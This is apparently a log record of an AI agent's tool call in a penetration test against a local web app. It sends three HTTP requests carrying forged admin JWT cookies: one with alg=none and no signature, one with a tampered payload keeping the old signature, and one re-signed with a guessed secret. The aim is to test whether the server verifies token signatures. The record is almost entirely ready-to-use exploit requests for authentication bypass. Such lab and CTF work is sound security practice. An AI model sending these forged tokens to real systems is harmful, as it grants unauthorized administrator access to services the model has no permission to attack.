# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"sess_plus_none_jwt","params":{"headers":{"Cookie":"auth_token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwidXNlcl9pZCI6MSwidXNlcl90eXBlIjoiYWRtaW4ifQ.; session=eyJ1c2VyX2lkIjoxMDAzMn0.aw5BKA.UZ4__SpUlTjsxuyxjcf3dtTzDrY"},"redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32936/dashboard"},"reason":"有效 session + alg=none admin JWT，正确隔离变量后重测签名校验","tool_name":"do_http_request"},{"identifier":"sess_plus_badsig_jwt","params":{"headers":{"Cookie":"auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwidXNlcl9pZCI6MSwidXNlcl90eXBlIjoiYWRtaW4ifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs; session=eyJ1c2VyX2lkIjoxMDAzMn0.aw5BKA.UZ4__SpUlTjsxuyxjcf3dtTzDrY"},"redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32936/dashboard"},"reason":"有效 session + 篡改 payload 保留原签名，验证是否验签","tool_name":"do_http_request"},{"identifier":"sess_plus_secret_jwt","params":{"headers":{"Cookie":"auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwidXNlcl9pZCI6MSwidXNlcl90eXBlIjoiYWRtaW4ifQ.Xycqc2okqOqfC8xUBRvsUdV_UsS6rBJ8JUN7ZIkWv3g; session=eyJ1c2VyX2lkIjoxMDAzMn0.aw5BKA.UZ4__SpUlTjsxuyxjcf3dtTzDrY"},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32936/dashboard"},"reason":"有效 session + secret 签名 admin JWT","tool_name":"do_http_request"}],"identifier":"retest_jwt_forgery_with_session"}
```

